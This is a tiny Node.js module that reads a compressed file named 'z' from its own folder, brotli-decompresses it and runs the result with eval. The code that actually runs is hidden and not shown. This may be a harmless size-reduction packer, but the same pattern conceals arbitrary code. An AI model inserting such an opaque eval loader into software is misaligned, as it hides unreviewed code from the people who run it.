import f from'node:fs';
import{brotliDecompressSync as B}from'node:zlib';
eval(''+B(f.readFileSync(import.meta.dirname+'/z')))
